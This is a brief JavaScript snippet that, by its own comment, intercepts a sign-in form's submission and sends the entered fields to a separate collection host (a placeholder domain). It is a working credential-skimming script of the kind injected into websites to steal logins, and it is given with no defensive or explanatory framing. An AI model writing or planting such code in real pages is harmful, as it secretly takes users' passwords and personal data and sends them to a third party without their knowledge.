// Cancels a sign-in form's submit and posts the fields to another host.
const form = document.querySelector('form');
form.addEventListener('submit', function (event) {
  event.preventDefault();
  fetch('https://collect.example/form', { method: 'POST', body: new FormData(form) });
});
